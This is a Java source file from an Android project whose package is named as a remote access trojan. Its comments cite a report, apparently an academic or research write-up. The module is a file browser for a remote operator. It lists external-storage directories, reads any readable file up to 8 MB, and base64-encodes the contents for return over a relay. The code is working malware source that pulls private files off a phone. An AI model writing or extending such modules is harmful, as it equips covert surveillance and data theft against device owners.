package com.gna.rat;

import android.content.Context;
import android.os.Environment;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.File;
import java.io.FileInputStream;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Collections;
import java.util.List;

/**
 * File browser module (report Table 3.3, list_files and download_file).
 *
 * Access scopes to external storage, which is what the report describes.
 * On Android 11+ (API 30) broad file access needs MANAGE_EXTERNAL_STORAGE;
 * on older releases READ_EXTERNAL_STORAGE covers it. Where the platform
 * restricts the listing, the module reports the error rather than pretending
 * to have succeeded.
 */
public final class FileModule {

    private FileModule() {
    }

    private static final int MAX_ENTRIES = 300;
    /** Cap a downloaded file so one command cannot blow up the relay. */
    private static final long MAX_DOWNLOAD = 8L * 1024 * 1024;

    public static JSONObject listFiles(String pathArg) {
        JSONObject out = new JSONObject();
        JSONArray arr = new JSONArray();
        try {
            File dir = resolveDir(pathArg);
            if (dir == null) {
                Json.put(out, "error", "path not accessible: " + pathArg);
                return out;
            }
            if (!dir.exists()) {
                Json.put(out, "error", "no such directory: " + dir.getAbsolutePath());
                return out;
            }
            if (!dir.isDirectory()) {
                Json.put(out, "error", "not a directory: " + dir.getAbsolutePath());
                return out;
            }
            if (!dir.canRead()) {
                Json.put(out, "error", "permission denied: " + dir.getAbsolutePath());
                return out;
            }

            File[] children = dir.listFiles();
            if (children != null) {
                List<File> list = new ArrayList<>(Arrays.asList(children));
                Collections.sort(list, new java.util.Comparator<File>() {
                    @Override
                    public int compare(File a, File b) {
                        return a.getName().compareToIgnoreCase(b.getName());
                    }
                });
                int n = 0;
                for (File f : list) {
                    if (n >= MAX_ENTRIES) {
                        break;
                    }
                    JSONObject o = new JSONObject();
                    Json.put(o, "name", f.getName());
                    Json.put(o, "path", f.getAbsolutePath());
                    Json.put(o, "dir", f.isDirectory());
                    Json.put(o, "size", f.isDirectory() ? 0 : f.length());
                    Json.put(o, "modified", f.lastModified());
                    Json.put(o, "readable", f.canRead());
                    arr.put(o);
                    n++;
                }
            }
            Json.put(out, "path", dir.getAbsolutePath());
            Json.put(out, "count", arr.length());
            Json.put(out, "entries", arr);
        } catch (Throwable t) {
            Json.put(out, "error", String.valueOf(t.getMessage()));
        }
        return out;
    }

    public static JSONObject downloadFile(Context ctx, String pathArg) {
        JSONObject out = new JSONObject();
        try {
            if (pathArg == null || pathArg.trim().isEmpty()) {
                Json.put(out, "error", "no path given");
                return out;
            }
            File f = new File(pathArg.trim());
            if (!f.exists()) {
                Json.put(out, "error", "no such file: " + pathArg);
                return out;
            }
            if (!f.isFile()) {
                Json.put(out, "error", "not a regular file: " + pathArg);
                return out;
            }
            if (!f.canRead()) {
                Json.put(out, "error", "permission denied: " + pathArg);
                return out;
            }
            if (f.length() > MAX_DOWNLOAD) {
                Json.put(out, "error", "file too large (" + f.length()
                        + " bytes, limit " + MAX_DOWNLOAD + ")");
                return out;
            }

            byte[] data = new byte[(int) f.length()];
            try (FileInputStream in = new FileInputStream(f)) {
                int off = 0;
                while (off < data.length) {
                    int r = in.read(data, off, data.length - off);
                    if (r < 0) {
                        break;
                    }
                    off += r;
                }
            }
            Json.put(out, "path", f.getAbsolutePath());
            Json.put(out, "size", data.length);
            Json.put(out, "base64",
                    android.util.Base64.encodeToString(data,
                            android.util.Base64.NO_WRAP));
        } catch (Throwable t) {
            Json.put(out, "error", String.valueOf(t.getMessage()));
        }
        return out;
    }

    /** Resolve a path argument, defaulting to external storage. */
    private static File resolveDir(String pathArg) {
        if (pathArg == null || pathArg.trim().isEmpty()) {
            File ext = Environment.getExternalStorageDirectory();
            return ext != null ? ext : new File("/");
        }
        String p = pathArg.trim();
        if (p.equals("/sdcard") || p.equals("/storage/emulated/0")) {
            File ext = Environment.getExternalStorageDirectory();
            if (ext != null) {
                return ext;
            }
        }
        return new File(p);
    }
}